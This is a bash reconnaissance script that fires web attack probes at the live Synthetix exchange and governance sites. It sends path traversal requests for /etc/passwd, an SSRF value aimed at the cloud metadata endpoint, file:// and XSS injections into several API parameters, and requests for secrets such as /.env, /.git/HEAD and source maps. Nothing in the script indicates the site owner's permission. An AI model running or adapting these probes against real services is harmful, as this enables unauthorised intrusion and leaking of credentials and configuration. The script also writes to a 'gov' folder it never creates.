#!/bin/bash
set -u
OUT=/tmp/out; rm -rf "$OUT"; mkdir -p "$OUT/sc" "$OUT/api" "$OUT/misc"
B=https://exchange.synthetix.io; UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36'
g(){ n=$1; u=$2; curl -sS -L -m 45 --compressed -A "$UA" -D "$OUT/api/$n.hdr" -o "$OUT/api/$n.body" -w "$n %{http_code} %{size_download} %{content_type} redir=%{redirect_url}\n" "$u" 2>&1 || true; }
S="symbol=BTC-USDT&side=long&leverage=10&pnlPercent=5&entryPrice=1&priceValue=2&isPositive=true&timestamp=2026-01-01&variant=mobile"
g sc_base "$B/api/share-card?$S&imageId=snx-3d"
g sc_unknown "$B/api/share-card?$S&imageId=zzz-not-real"
g sc_trav1 "$B/api/share-card?$S&imageId=..%2F..%2F..%2Fetc%2Fpasswd"
g sc_trav2 "$B/api/share-card?$S&imageId=....%2F%2F....%2F%2Fetc%2Fpasswd"
g sc_url "$B/api/share-card?$S&imageId=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2F"
g sc_file "$B/api/share-card?$S&imageId=file%3A%2F%2F%2Fetc%2Fpasswd"
g sc_lever_abc "$B/api/share-card?symbol=BTC-USDT&side=long&leverage=abc&pnlPercent=5&entryPrice=1&priceValue=2&isPositive=true"
g sc_pnl_abc "$B/api/share-card?symbol=BTC-USDT&side=long&leverage=10&pnlPercent=abc&entryPrice=1&priceValue=2&isPositive=true"
g sc_side_bad "$B/api/share-card?symbol=BTC-USDT&side=%3Cscript%3E&leverage=10&pnlPercent=5&entryPrice=1&priceValue=2&isPositive=true"
g macro_btc "$B/api/macro-price?symbol=BTC"
g macro_btcusdt "$B/api/macro-price?symbol=BTC-USDT"
g macro_xss "$B/api/macro-price?symbol=%3Cscript%3Ealert(1)%3C%2Fscript%3E"
g macro_cb "$B/api/macro-price?symbol=BTC&callback=alert"
g macro_none "$B/api/macro-price"
g insights_btc "$B/api/market-insights?symbol=BTC"
g insights_eth "$B/api/market-insights?symbol=ETH"
g insights_btcud "$B/api/market-insights?symbol=BTC-USD"
g funding_sym "$B/api/funding-comparison?symbol=BTC"
g funding_xss "$B/api/funding-comparison?x=%3Cscript%3E"
g leaderboard_q "$B/api/leaderboard?limit=1&search=%3Cscript%3E"
g tw_status "$B/api/twitter/status"
g tw_link "$B/api/twitter/link"
g tw_verify "$B/api/twitter/verify"
g tw_me "$B/api/twitter/me"
g oi "$B/api/open-interest"
g dvol2 "$B/api/dvol?x=1"
g fg "$B/api/fear-greed?x=1"
g referral_teamlead_xss "$B/api/referral-teamlead?address=%3Cscript%3Ealert(1)%3C%2Fscript%3E"
g referral_teams_a "$B/api/referral-teams?address=0x0000000000000000000000000000000000000001"
# portfolio/referral pages etc all SPA; check /.well-known and common files
for p in /.env /config.json /manifest.json /asset-manifest.json /version.json /api-docs /openapi.json /api/v1/health /images/share-card/snx-3d.png /tradingview/charting_library/charting_library.standalone.js /.git/HEAD /vercel.json /package.json; do
  n=$(echo "$p" | tr '/.' '__'); curl -sS -L -m 30 --compressed -A "$UA" -D "$OUT/misc/$n.hdr" -o "$OUT/misc/$n.body" -w "misc $p %{http_code} %{size_download} %{content_type}\n" "$B$p" 2>&1 || true
done
# gov live js/map
curl -sS -L -m 60 --compressed -A "$UA" -o "$OUT/gov/main.js" -w "gov main.js %{http_code} %{size_download} %{content_type}\n" https://governance.synthetix.io/main.js || true
curl -sS -L -m 60 --compressed -A "$UA" -o "$OUT/gov/main.js.map" -w "gov main.js.map %{http_code} %{size_download} %{content_type}\n" https://governance.synthetix.io/main.js.map || true
sha256sum "$OUT/gov/main.js" "$OUT/gov/main.js.map" 2>/dev/null | cut -c1-80
echo "### DONE $(date -u +%FT%TZ)"
